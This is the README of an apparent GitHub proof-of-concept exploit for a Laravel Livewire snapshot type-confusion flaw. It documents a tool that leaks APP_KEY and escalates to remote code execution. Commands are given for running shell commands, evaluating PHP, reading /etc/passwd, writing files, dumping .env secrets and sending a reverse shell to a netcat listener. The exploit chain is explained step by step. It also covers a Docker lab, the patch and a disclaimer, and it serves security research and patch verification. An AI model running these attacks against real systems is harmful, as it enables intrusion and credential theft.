<h1 align="center">Laravel Livewire RCE (GHSA-cj62-77f8-5j8p) PoC</h1>

<p align="center">
    <img src="https://api.visitorbadge.io/api/visitors?path=https%3A%2F%2Fgithub.com%2Fjoshuavanderpoll%2FGHSA-cj62-77f8-5j8p&label=Views&countColor=%2337d67a" />
    <img src="https://img.shields.io/badge/python-%23FFDF76.svg?style=for-the-badge&logo=python&logoColor=black" alt="Python">
</p>

<p align="center">
    <img src="assets/demo.gif" alt="Demo">
</p>

## Description

Unauthenticated APP_KEY disclosure and RCE via snapshot type confusion in Laravel Livewire 4.3.2 through 4.4.13 (fixed in 4.4.14).

Any public component using `WithPagination` leaks `APP_KEY` through `phpinfo()`. On apps with cookie sessions the key escalates to unauthenticated remote code execution.

**Affected versions:** Livewire >= 4.3.2, < 4.4.14 on Laravel 10 through 13

Full write-up: **[Laravel Livewire RCE: Root Cause, Stock Route and Lab PoC](https://hackindex.io/research/laravel-livewire-rce-snapshot-type-confusion)**

## Features

- **APP_KEY disclosure:** leak the application key over HTTP without authentication
- **Command execution:** run shell commands on cookie-session targets (`--command`)
- **Code execution:** evaluate raw PHP on the target (`--code`)
- **File read/write:** read or write arbitrary files (`--read-file`, `--write-file`)
- **Reverse shell:** PHP socket reverse shell, no bash/busybox dependency (`--shell`)
- **Check mode:** non-breaking vulnerability check without exploitation (`--check`)
- **Environment dump:** extract the full `.env` from phpinfo (`--dump-env`)
- **JSON output:** machine-readable results for automation (`--json`)

## Installation

### Linux / macOS
```bash
git clone https://github.com/joshuavanderpoll/GHSA-cj62-77f8-5j8p.git
cd GHSA-cj62-77f8-5j8p
```

### Windows
```bash
git clone https://github.com/joshuavanderpoll/GHSA-cj62-77f8-5j8p.git
cd GHSA-cj62-77f8-5j8p
```

No dependencies beyond Python 3 standard library. RCE modes (`--command`, `--code`, `--shell`, `--read-file`, `--write-file`) also need the `openssl` binary in PATH.

## Usage

```
python3 GHSA-cj62-77f8-5j8p.py [options] <url>
```

| Flag | Description |
|------|-------------|
| `--check` | Non-breaking check only (disclose key, no exploit) |
| `--command CMD`, `-c CMD` | Run a shell command on a cookie-session target |
| `--code PHP` | Evaluate raw PHP code |
| `--read-file PATH`, `-r PATH` | Read a file on the target |
| `--write-file CONTENT PATH`, `-w CONTENT PATH` | Write content to a file on the target |
| `--shell` | Send a PHP reverse shell (requires `--lhost` and `--lport`) |
| `--lhost HOST` | Listener host for `--shell` |
| `--lport PORT` | Listener port for `--shell` |
| `--force` | Skip status-code checks when reading payload output |
| `--dump-env` | Dump the full process environment from phpinfo |
| `--cookie-name NAME` | Override the auto-detected session cookie name |
| `--path PAGE` | Page with pagination (when home page does not link to it) |
| `--json` | Print results as JSON |
| `--timeout S`, `-timeout S` | HTTP timeout in seconds (default: 10) |
| `--user-agent UA`, `-useragent UA` | Custom User-Agent header |
| `--insecure` | Accept any TLS certificate |

---

### Check (non-breaking)

```bash
python3 GHSA-cj62-77f8-5j8p.py --check http://target.example.com
```

---

### Command execution

```bash
python3 GHSA-cj62-77f8-5j8p.py --command "id" http://target.example.com
```

---

### Code execution

```bash
python3 GHSA-cj62-77f8-5j8p.py --code "echo PHP_VERSION;" http://target.example.com
```

---

### File read

```bash
python3 GHSA-cj62-77f8-5j8p.py --read-file /etc/passwd http://target.example.com
```

---

### File write

```bash
python3 GHSA-cj62-77f8-5j8p.py --write-file "content here" /var/www/html/public/test.txt http://target.example.com
```

---

### Reverse shell

```bash
# Terminal 1: start listener
nc -lvnp 4444

# Terminal 2: send payload
python3 GHSA-cj62-77f8-5j8p.py --shell --lhost 10.0.0.1 --lport 4444 http://target.example.com
```

---

### Minimal version

`GHSA-cj62-77f8-5j8p.min.py` contains only the disclosure chain with no styling, no arguments beyond the URL, and no RCE. Useful for quick checks or as a reference implementation.

```bash
python3 GHSA-cj62-77f8-5j8p.min.py http://target.example.com
```

## Docker Lab

Docker Compose environment with three Laravel 12 apps for local testing.
Check [DOCKER.md](/docker/DOCKER.md) for details.

| Port | Service | Description |
|------|---------|-------------|
| 8888 | app | Livewire 4.4.13 (vulnerable, database sessions) |
| 8889 | patched | Livewire 4.4.14 (patched) |
| 8890 | cookie | Livewire 4.4.13 (vulnerable, cookie sessions, RCE target) |

```bash
cd docker/
docker compose up -d --build
cd ..

# Disclosure only
python3 GHSA-cj62-77f8-5j8p.py --check http://localhost:8888

# Full RCE on cookie-session target
python3 GHSA-cj62-77f8-5j8p.py --command "id" http://localhost:8890

# Patched target (should report not vulnerable)
python3 GHSA-cj62-77f8-5j8p.py --check http://localhost:8889
```

## How it works

1. **Entry.** A multipart boundary containing `/json` makes Livewire treat the request as JSON while Laravel still parses the uploaded file. `setPage` parks the file object in the paginator.
2. **Sign a type.** `getPage` reads a type tag from the visitor-controlled `Referer` header and lays it on the file object. The server signs `{"s":"elcln","class":"Illuminate\\Support\\LazyCollection"}` as provided.
3. **Make the class.** A later update trusts the signed type and calls `EloquentCollectionSynth`, which runs `new $class()` without checking the class is an Eloquent collection. `LazyCollection` is created.
4. **Set its source.** `getPage('...source')` reads `?...[source]=phpinfo` from the `Referer` and sets the public `source` property.
5. **Call it.** `LazyCollection::jsonSerialize()` calls `all()`, which calls `source()`. `phpinfo()` runs and writes `APP_KEY` into the response.

The RCE step is **not** a Livewire gadget. It uses the disclosed `APP_KEY` to forge an encrypted session cookie carrying a `Laravel\SerializableClosure\Serializers\Native` payload (equivalent to phpggc `Laravel/RCE`, built inline). This is the [CVE-2024-55556](https://www.rapid7.com/db/vulnerabilities/cve-2024-55556/) and CVE-2018-15133 lineage.

## The fix

Upgrade to Livewire 4.4.14 or later:

```bash
composer update livewire/livewire --with-dependencies
```

4.4.14 adds a `hydratesChildren()` guard in `getMetaForPath()`, type-checks the Eloquent-collection synthesizer, and requires a real JSON content type on the update endpoint. If an app ran an affected version while reachable, rotate `APP_KEY` and all credentials stored in configuration.

## References

- [Livewire](https://livewire.laravel.com)
- [GitHub Advisory: GHSA-cj62-77f8-5j8p](https://github.com/livewire/livewire/security/advisories/GHSA-cj62-77f8-5j8p)
- [CVE-2024-55556 (cookie RCE lineage)](https://www.rapid7.com/db/vulnerabilities/cve-2024-55556/)
- [HackIndex Research](https://hackindex.io/research/laravel-livewire-rce-snapshot-type-confusion)

## Credits

Vulnerability found and reported by kryzi ([@lukmanazri](https://github.com/lukmanazri)) and [@vicevirus](https://github.com/vicevirus). This repository is an independent lab and analysis by [HackIndex](https://hackindex.io) Research.

## Disclaimer

For authorized testing and research only. See [SECURITY.md](SECURITY.md).
